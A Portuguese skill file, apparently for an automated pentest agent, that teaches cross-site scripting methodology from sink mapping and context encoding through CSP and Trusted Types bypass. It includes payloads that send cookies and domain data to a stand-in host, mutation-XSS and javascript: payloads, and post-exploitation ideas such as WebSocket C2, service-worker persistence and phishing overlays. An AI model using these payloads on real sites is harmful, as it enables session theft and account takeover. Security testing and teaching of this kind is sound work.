---
name: xss
description: Cross-site scripting refletido, armazenado e DOM-based, com classificacao de contexto por sink, payload minimo por contexto e bypass de CSP/Trusted Types
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# XSS

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Cross-site scripting (XSS) surge em toda string influenciada pelo usuario que chega a um contexto de render sem estar estritamente codificada para aquele sink. Persiste porque as bordas de contexto, parser e framework sao complexas; trate o dado como nao confiavel ate ele estar codificado para o sink exato e coberto por politica de runtime (CSP/Trusted Types).

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidencia de pe quando houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
O que decide a execucao e o par contexto + sink, nao a forca bruta de payload. Por isso o trabalho comeca mapeando a fonte (URL/query/hash, referrer, postMessage, storage, JSON do servidor) ate o sink, classificando o contexto (no HTML, atributo, URL, bloco de script, event handler, eval-like em JS, CSS, SVG) e so entao montando o payload minimo daquele contexto. Payload pequeno com evidencia forte vale mais que catalogo.

### Superficie

Tipos: refletido, armazenado e DOM-based em shell web/mobile/desktop. Contextos: HTML, atributo, URL, JS, CSS, SVG/MathML, Markdown, PDF. Frameworks com sink proprio: React/Vue/Angular/Svelte, template engine, SSR/ISR. Defesas a contornar: CSP/Trusted Types, DOMPurify, auto-escaping de framework.

Pontos de injecao no servidor: template (Jinja/EJS/Handlebars), framework SSR, renderer de email/PDF. No cliente: `innerHTML`/`outerHTML`/`insertAdjacentHTML`, template literal, `dangerouslySetInnerHTML`, `v-html`, `$sce.trustAsHtml`, `{@html}` do Svelte. Via URL/DOM: `location.hash`/`search`, `document.referrer`, base href, atributo `data-*`. Via evento: `onerror`/`onload`/`onfocus`/`onclick` e handler `javascript:`. Cross-contexto: postMessage, WebSocket, local/sessionStorage, IndexedDB. Via arquivo: nome e EXIF de imagem/SVG/XML.

### Codificacao por contexto

- **Texto HTML:** codifique `< > & " '`.
- **Valor de atributo:** codifique `" ' < > &` e mantenha o atributo entre aspas.
- **URL:** valide o esquema por allowlist (https/mailto/tel) e proiba `javascript:`/`data:`.
- **String JS:** escape aspas, backslash e quebra de linha; prefira `JSON.stringify`.
- **CSS:** evite injetar em style; cuidado com `url()` e `expression()`.
- **SVG/MathML:** trate como conteudo ativo - muitas tags executam via onload ou evento de animacao.

### Classes de bug

**DOM.** Fonte (`location.*`, `document.referrer`, postMessage, storage, mensagem de service worker) chega a sink (`innerHTML`, `document.write`, `setAttribute`, `setTimeout` com string, `eval`/`Function`, `new Worker` com blob). Padrao vulneravel:
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
Exploit: `?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

**Mutacao.** Abuse os reparos do parser para transformar marcacao de aparencia segura em codigo executavel:
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
```

**Injecao de template client-side.** Engine que avalia expressao (AngularJS legado, helper do Handlebars, template lodash):
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
```

**Bypass de CSP.** Politica fraca (sem nonce/hash, wildcard, `data:`/`blob:` ou evento inline permitido), gadget de script (endpoint JSONP, biblioteca que expoe construtor de funcao), import map frouxo, injecao de tag base para reapontar script relativo, e import dinamico de modulo com origem permitida.

**Bypass de Trusted Types.** Politica customizada que devolve string nao sanitizada e sink nao coberto (CSS, handler de URL) por onde pivotar.

### Payloads por contexto

- No HTML: `<svg onload=alert(1)>`
- Atributo com aspas: `" autofocus onfocus=alert(1) x="`
- Atributo sem aspas: `onmouseover=alert(1)`
- String JS: `"-alert(1)-"`
- URL: `javascript:alert(1)`

### Por framework

React: sink primario `dangerouslySetInnerHTML`; secundario, handler ou URL vindos de input. Vue: `v-html` e binding dinamico de atributo; mismatch de hidratacao SSR pode reinterpretar conteudo. Angular: injecao de expressao legada (pre-1.6) e uso indevido das APIs de trust do `$sce`. Svelte: `{@html}` e atributo dinamico. Markdown/rich text: renderer costuma deixar HTML passar; sanitize pos-render e proiba HTML inline.

### Contextos especiais

Email: a maioria dos clientes tira script mas deixa CSS/conteudo remoto - nao presuma execucao de JS. PDF: engine pode executar JS em anotacao ou link; teste `javascript:` em link e acao de submit. Upload: SVG/HTML servido como `text/html` ou `image/svg+xml` pode executar inline - verifique content-type, `Content-Disposition: attachment` e `X-Content-Type-Options: nosniff`.

### Pos-exploracao

Exfiltracao de sessao/token (prefira fetch/XHR a image beacon), C2 em tempo real por WebSocket com conjunto de comando estrito, persistencia por registro de service worker ou reinjecao via localStorage, e impacto por hijack de role, cadeia com CSRF, port scan interno por fetch e overlay de phishing de credencial.

### Validacao

1. Payload minimo e o contexto (tipo de sink) com evidencia de DOM ou rede antes/depois.
2. Execucao cross-browser quando relevante, ou explicacao do comportamento especifico do parser.
3. Bypass das defesas declaradas (sanitizer, CSP/Trusted Types) com prova.
4. Impacto alem do alert: dado acessado, acao executada, persistencia obtida.

### Falsos positivos

- Conteudo refletido codificado com seguranca no contexto exato.
- CSP com nonce/hash e sem handler inline/de evento.
- Trusted Types aplicado nos sinks; DOMPurify estrito com allowlist de URI.
- Contexto scriptavel desativado (sem passthrough de HTML, esquema de URL seguro imposto).

### Impacto

Hijack de sessao e roubo de credencial, account takeover por exfiltracao de token, cadeia com CSRF para acao que muda estado, distribuicao de malware e phishing, e comprometimento persistente via service worker.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
